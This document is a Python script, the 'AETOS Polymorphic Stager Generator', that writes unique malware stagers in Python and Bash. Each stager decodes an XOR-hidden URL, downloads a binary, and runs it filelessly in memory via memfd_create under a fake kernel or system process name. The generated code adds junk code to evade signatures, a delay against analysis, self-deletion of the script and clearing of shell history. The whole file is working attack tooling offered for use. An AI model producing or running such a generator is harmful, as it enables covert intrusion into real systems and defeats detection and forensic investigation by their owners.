#!/usr/bin/env python3
"""
AETOS Polymorphic Stager Generator
-----------------------------------
Generates unique, single-use stagers for initial payload delivery.
Each generated stager has:
  - Random variable names
  - Per-instance XOR key for URL obfuscation
  - Randomized junk code insertion
  - Unique code structure (reordered functions, varied syntax)

Usage:
  python3 generate_stager.py --url <downloader_url> --format [python|bash] --output <file>
"""

import argparse
import os
import random
import string
import base64
import hashlib
import textwrap
from datetime import datetime


# ─── Random Name Generation ────────────────────────────────────────────────────

# Pools for generating plausible-looking variable/function names
_PREFIXES = [
    "cfg", "buf", "ctx", "mgr", "hdl", "sess", "conn", "req", "res", "tmp",
    "proc", "sys", "env", "lib", "mod", "svc", "wkr", "thr", "evt", "sig",
    "dat", "blk", "seg", "idx", "ptr", "ref", "val", "obj", "node", "tok",
]

_SUFFIXES = [
    "handler", "loader", "parser", "manager", "worker", "service", "helper",
    "factory", "builder", "adapter", "wrapper", "context", "buffer", "cache",
    "store", "queue", "pool", "engine", "driver", "module", "init", "core",
]

_FUNC_VERBS = [
    "init", "load", "parse", "resolve", "validate", "configure", "setup",
    "process", "handle", "dispatch", "execute", "prepare", "finalize",
    "bootstrap", "sync", "update", "refresh", "acquire", "release", "check",
]


def _rand_name(min_len: int = 4, max_len: int = 12) -> str:
    """Generate a random plausible variable name."""
    choice = random.randint(0, 2)
    if choice == 0:
        # prefix + random suffix
        return random.choice(_PREFIXES) + "_" + ''.join(
            random.choices(string.ascii_lowercase, k=random.randint(3, 6))
        )
    elif choice == 1:
        # prefix + suffix from pool
        return random.choice(_PREFIXES) + "_" + random.choice(_SUFFIXES)
    else:
        # underscore-separated random words
        parts = random.randint(2, 3)
        return '_'.join(
            ''.join(random.choices(string.ascii_lowercase, k=random.randint(3, 5)))
            for _ in range(parts)
        )


def _rand_func_name() -> str:
    """Generate a random plausible function name."""
    return random.choice(_FUNC_VERBS) + "_" + ''.join(
        random.choices(string.ascii_lowercase, k=random.randint(3, 7))
    )


# ─── XOR Encoding ──────────────────────────────────────────────────────────────

def xor_encode(data: bytes, key: bytes) -> bytes:
    """XOR encode data with a repeating key."""
    return bytes(d ^ key[i % len(key)] for i, d in enumerate(data))


def generate_xor_key(length: int = 16) -> bytes:
    """Generate a cryptographically random XOR key."""
    return os.urandom(length)


# ─── Junk Code Generation ──────────────────────────────────────────────────────

def _python_junk_block() -> str:
    """Generate a block of realistic-looking Python junk code."""
    templates = [
        # Fake config parsing
        lambda: textwrap.dedent(f"""
            {_rand_name()} = {{}}
            for {_rand_name()} in range({random.randint(1, 5)}):
                {_rand_name()} = {random.randint(100, 9999)}
        """).strip(),

        # Fake hash computation
        lambda: textwrap.dedent(f"""
            {_rand_name()} = hashlib.sha256(b"{os.urandom(8).hex()}").hexdigest()
            if len({_rand_name()}) < 0:
                pass
        """).strip(),

        # Fake string manipulation
        lambda: textwrap.dedent(f"""
            {_rand_name()} = "{os.urandom(12).hex()}"
            {_rand_name()} = {_rand_name()}[::-1]
        """).strip(),

        # Fake timing operation  
        lambda: textwrap.dedent(f"""
            {_rand_name()} = int(time.time()) % {random.randint(100, 9999)}
            {_rand_name()} = {_rand_name()} ^ {random.randint(1, 255)}
        """).strip(),

        # Fake list operation
        lambda: textwrap.dedent(f"""
            {_rand_name()} = [{random.randint(0, 255)} for _ in range({random.randint(4, 16)})]
            {_rand_name()} = sum({_rand_name()}) & 0xff
        """).strip(),

        # Fake environment check
        lambda: textwrap.dedent(f"""
            {_rand_name()} = os.environ.get("{_rand_name()}", "{os.urandom(4).hex()}")
            {_rand_name()} = len({_rand_name()})
        """).strip(),
    ]
    return random.choice(templates)()


def _bash_junk_block() -> str:
    """Generate a block of realistic-looking Bash junk code."""
    templates = [
        lambda: f'{_rand_name()}=$(echo "{os.urandom(8).hex()}" | md5sum | cut -d" " -f1)',
        lambda: f'{_rand_name()}=$((RANDOM % {random.randint(100, 9999)}))',
        lambda: f'for {_rand_name()} in $(seq 1 {random.randint(1, 3)}); do : ; done',
        lambda: f'{_rand_name()}=$(date +%s); {_rand_name()}=$(( {_rand_name()} ^ {random.randint(1, 255)} ))',
        lambda: f'{_rand_name()}=$(cat /proc/uptime 2>/dev/null | cut -d. -f1); : "${{{_rand_name()}:=0}}"',
        lambda: f'{_rand_name()}=$(printf "%d" 0x{os.urandom(2).hex()})',
    ]
    return random.choice(templates)()


# ─── Python Stager Generator ───────────────────────────────────────────────────

def generate_python_stager(url: str) -> str:
    """
    Generate a polymorphic Python stager.
    
    The stager:
      1. XOR-decodes the embedded URL
      2. Fetches the downloader binary from the decoded URL
      3. Creates an anonymous file descriptor via memfd_create
      4. Writes the binary to the fd
      5. Executes via /proc/self/fd/<fd> (fileless execution)
    """
    xor_key = generate_xor_key(random.randint(12, 32))
    encoded_url = xor_encode(url.encode(), xor_key)

    # Generate unique variable names for every reference
    v = {k: _rand_name() for k in [
        'libc', 'fd', 'url_enc', 'xor_key', 'url_raw', 'url_str',
        'req', 'resp', 'payload', 'fd_path', 'chunk', 'result',
        'key_len', 'decoded', 'idx', 'func_decode', 'func_fetch',
        'func_inject', 'func_main', 'sleep_base', 'jitter',
    ]}

    # Random number of junk blocks to insert
    num_junk = random.randint(3, 7)
    junk_before = '\n'.join(_python_junk_block() for _ in range(num_junk // 2))
    junk_middle = '\n'.join(_python_junk_block() for _ in range(num_junk - num_junk // 2))

    # Choose random import order and add some unused imports for cover
    extra_imports = random.sample([
        'import socket', 'import struct', 'import json',
        'import signal', 'import threading', 'import errno',
        'import hashlib', 'import tempfile', 'import io',
    ], k=random.randint(2, 4))

    # Randomize the sleep jitter values
    sleep_base = round(random.uniform(0.5, 3.0), 1)
    jitter_max = round(random.uniform(0.5, 2.0), 1)

    # Build the decode function name and logic
    decode_func = _rand_func_name()
    fetch_func = _rand_func_name()
    inject_func = _rand_func_name()
    main_func = _rand_func_name()

    # Decide on memfd_create syscall number (Linux x86_64 = 319)
    syscall_nr = 319

    stager = f'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
System service configuration module.
Auto-generated: {datetime.now().strftime("%Y-%m-%d")}
Build: {os.urandom(4).hex()}
"""

import ctypes
import ctypes.util
import os
import sys
import time
import urllib.request
{chr(10).join(extra_imports)}

# ── Configuration ──
{v['url_enc']} = {list(encoded_url)}
{v['xor_key']} = {list(xor_key)}

{junk_before}

def {decode_func}({v['url_enc']}_p, {v['xor_key']}_p):
    """Decode obfuscated configuration string."""
    {v['key_len']} = len({v['xor_key']}_p)
    {v['decoded']} = bytearray(len({v['url_enc']}_p))
    for {v['idx']} in range(len({v['url_enc']}_p)):
        {v['decoded']}[{v['idx']}] = {v['url_enc']}_p[{v['idx']}] ^ {v['xor_key']}_p[{v['idx']} % {v['key_len']}]
    return bytes({v['decoded']}).decode('utf-8')

def {fetch_func}({v['url_str']}):
    """Retrieve configuration payload from distribution point."""
    {v['req']} = urllib.request.Request(
        {v['url_str']},
        headers={{
            'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 '
                          '(KHTML, like Gecko) Chrome/{random.randint(110, 125)}.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'identity',
            'Connection': 'keep-alive',
            'Cache-Control': 'no-cache',
        }}
    )
    try:
        {v['resp']} = urllib.request.urlopen({v['req']}, timeout=30)
        return {v['resp']}.read()
    except Exception:
        return None

{junk_middle}

def {inject_func}({v['payload']}):
    """Load configuration into runtime environment."""
    if {v['payload']} is None or len({v['payload']}) == 0:
        return False

    try:
        # Resolve libc and invoke memfd_create for anonymous file descriptor
        {v['libc']} = ctypes.CDLL(ctypes.util.find_library('c'), use_errno=True)
        
        # memfd_create(name, flags) — MFD_CLOEXEC = 0x0001
        {v['libc']}.memfd_create.restype = ctypes.c_int
        {v['libc']}.memfd_create.argtypes = [ctypes.c_char_p, ctypes.c_uint]
        {v['fd']} = {v['libc']}.memfd_create(b"", 0x0001)
        
        if {v['fd']} < 0:
            return False

        # Write payload to anonymous fd
        os.write({v['fd']}, {v['payload']})

        # Build execution path from /proc/self/fd
        {v['fd_path']} = f"/proc/self/fd/{{{v['fd']}}}"

        # Detach and execute
        if os.fork() == 0:
            os.setsid()
            os.execve(
                {v['fd_path']},
                ["{random.choice(["worker", "kthread", "systemd-helper", "dbus-broker", "polkitd"])}"],
                dict(os.environ)
            )
        return True
    except Exception:
        return False

def {main_func}():
    """Primary entry point for service configuration."""
    # Anti-trivial-analysis: brief randomized delay
    time.sleep({sleep_base} + (os.getpid() % 100) * {jitter_max / 100:.4f})

    # Decode distribution URL
    {v['url_str']} = {decode_func}({v['url_enc']}, {v['xor_key']})

    # Attempt retrieval with retry logic
    {v['payload']} = None
    for _ in range({random.randint(3, 5)}):
        {v['payload']} = {fetch_func}({v['url_str']})
        if {v['payload']} is not None:
            break
        time.sleep({sleep_base} + {random.uniform(1.0, 5.0):.1f})

    if {v['payload']} is not None:
        {inject_func}({v['payload']})

    # Clean up argv to reduce forensic footprint
    try:
        ctypes.CDLL(ctypes.util.find_library('c')).prctl(15, b"\\x00" * 16, 0, 0, 0)
    except Exception:
        pass

if __name__ == "__main__":
    {main_func}()
'''
    return stager.strip()


# ─── Bash Stager Generator ─────────────────────────────────────────────────────

def generate_bash_stager(url: str) -> str:
    """
    Generate a polymorphic Bash stager.
    
    Uses Python one-liner via memfd_create for fileless execution.
    The stager itself is pure Bash with obfuscated URL.
    """
    xor_key = generate_xor_key(random.randint(8, 20))
    encoded_url = xor_encode(url.encode(), xor_key)

    # Variable names
    v = {k: _rand_name() for k in [
        'encoded', 'key', 'decoded', 'payload', 'fd', 'i',
        'chr_val', 'result', 'tmp', 'status',
    ]}

    num_junk = random.randint(2, 5)
    junk_lines = '\n'.join(_bash_junk_block() for _ in range(num_junk))

    # Convert byte arrays to bash-compatible format
    encoded_hex = ' '.join(f'{b}' for b in encoded_url)
    key_hex = ' '.join(f'{b}' for b in xor_key)

    # Random process name for masquerading
    proc_name = random.choice([
        "kworker/0:1", "migration/2", "ksoftirqd/0",
        "rcu_sched", "watchdog/0", "kdevtmpfs",
    ])

    stager = f'''#!/bin/bash
# System configuration helper — build {os.urandom(4).hex()}
# Auto-generated: {datetime.now().strftime("%Y-%m-%d")}

{junk_lines}

# Configuration data (encoded)
{v['encoded']}=({encoded_hex})
{v['key']}=({key_hex})

# Decode configuration
{v['decoded']}=""
{v['tmp']}=${{#{v['key']}[@]}}
for {v['i']} in $(seq 0 $(( ${{#{v['encoded']}[@]}} - 1 )) ); do
    {v['chr_val']}=$(( ${{{{ {v['encoded']}[{v['i']}] }}}} ^ ${{{{ {v['key']}[$(( {v['i']} % {v['tmp']} ))] }}}} ))
    {v['decoded']}="${{{v['decoded']}}}$(printf "\\\\x$(printf '%02x' ${v['chr_val']})")"
done
{v['result']}=$(echo -e "${v['decoded']}")

# Retrieve and execute in-memory (fileless via memfd_create)
python3 -c "
import ctypes, ctypes.util, os, urllib.request
L=ctypes.CDLL(ctypes.util.find_library('c'),use_errno=True)
L.memfd_create.restype=ctypes.c_int
L.memfd_create.argtypes=[ctypes.c_char_p,ctypes.c_uint]
f=L.memfd_create(b'',1)
r=urllib.request.Request('${{{{ {v['result']} }}}}',headers={{'User-Agent':'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{random.randint(110,125)}.0.0.0 Safari/537.36'}})
d=urllib.request.urlopen(r,timeout=30).read()
os.write(f,d)
p=f'/proc/self/fd/{{f}}'
if os.fork()==0:
    os.setsid()
    os.execve(p,['{proc_name}'],dict(os.environ))
" 2>/dev/null &

# Clean up: overwrite script and unlink
{v['status']}=$?
if [ ${v['status']} -eq 0 ]; then
    # Scrub this script from disk
    {v['tmp']}=$(readlink -f "$0" 2>/dev/null)
    if [ -n "${v['tmp']}" ] && [ -f "${v['tmp']}" ]; then
        dd if=/dev/urandom of="${v['tmp']}" bs=$(stat -c%s "${v['tmp']}") count=1 conv=notrunc 2>/dev/null
        rm -f "${v['tmp']}" 2>/dev/null
    fi
fi

# Scrub bash history for this session
unset HISTFILE
history -c 2>/dev/null
'''
    return stager.strip()


# ─── CLI Interface ─────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="AETOS Polymorphic Stager Generator",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent("""
            Examples:
              %(prog)s --url https://cdn.example.com/update.bin --format python --output stager.py
              %(prog)s --url https://cdn.example.com/update.bin --format bash --output stager.sh
              %(prog)s --url https://cdn.example.com/update.bin --format both --output-dir ./stagers/
              %(prog)s --url https://cdn.example.com/update.bin --batch 10 --format python --output-dir ./batch/
        """)
    )

    parser.add_argument(
        '--url', required=True,
        help='URL of the Downloader binary to fetch (will be XOR-encoded in stager)'
    )
    parser.add_argument(
        '--format', choices=['python', 'bash', 'both'], default='python',
        help='Stager format to generate (default: python)'
    )
    parser.add_argument(
        '--output', '-o',
        help='Output file path (for single stager generation)'
    )
    parser.add_argument(
        '--output-dir', '-d',
        help='Output directory (for batch generation or --format both)'
    )
    parser.add_argument(
        '--batch', type=int, default=1,
        help='Number of unique stagers to generate (default: 1)'
    )
    parser.add_argument(
        '--verify', action='store_true',
        help='Verify generated stagers have unique hashes'
    )

    args = parser.parse_args()

    # Validate arguments
    if args.batch > 1 and not args.output_dir:
        parser.error("--output-dir is required for batch generation (--batch > 1)")

    if args.format == 'both' and not args.output_dir:
        parser.error("--output-dir is required when --format is 'both'")

    # Create output directory if needed
    if args.output_dir:
        os.makedirs(args.output_dir, exist_ok=True)

    generated_hashes = set()
    generated_files = []

    for i in range(args.batch):
        formats_to_gen = ['python', 'bash'] if args.format == 'both' else [args.format]

        for fmt in formats_to_gen:
            if fmt == 'python':
                code = generate_python_stager(args.url)
                ext = '.py'
            else:
                code = generate_bash_stager(args.url)
                ext = '.sh'

            # Determine output path
            if args.batch > 1 or args.output_dir:
                filename = f"stager_{i:04d}{ext}"
                filepath = os.path.join(args.output_dir, filename)
            elif args.output:
                filepath = args.output
            else:
                filepath = f"stager{ext}"

            # Write stager
            with open(filepath, 'w') as f:
                f.write(code + '\n')
            os.chmod(filepath, 0o700)

            # Track hash for verification
            code_hash = hashlib.sha256(code.encode()).hexdigest()[:16]
            generated_hashes.add(code_hash)
            generated_files.append((filepath, code_hash))

            print(f"[+] Generated: {filepath}  [SHA256: {code_hash}...]")

    # Verification
    if args.verify:
        print(f"\n[*] Verification Results:")
        print(f"    Total generated:  {len(generated_files)}")
        print(f"    Unique hashes:    {len(generated_hashes)}")
        if len(generated_hashes) == len(generated_files):
            print(f"    Status:           PASS — all stagers are unique")
        else:
            collisions = len(generated_files) - len(generated_hashes)
            print(f"    Status:           WARN — {collisions} hash collision(s) detected")

    print(f"\n[*] Generation complete. {len(generated_files)} stager(s) written.")


if __name__ == '__main__':
    main()
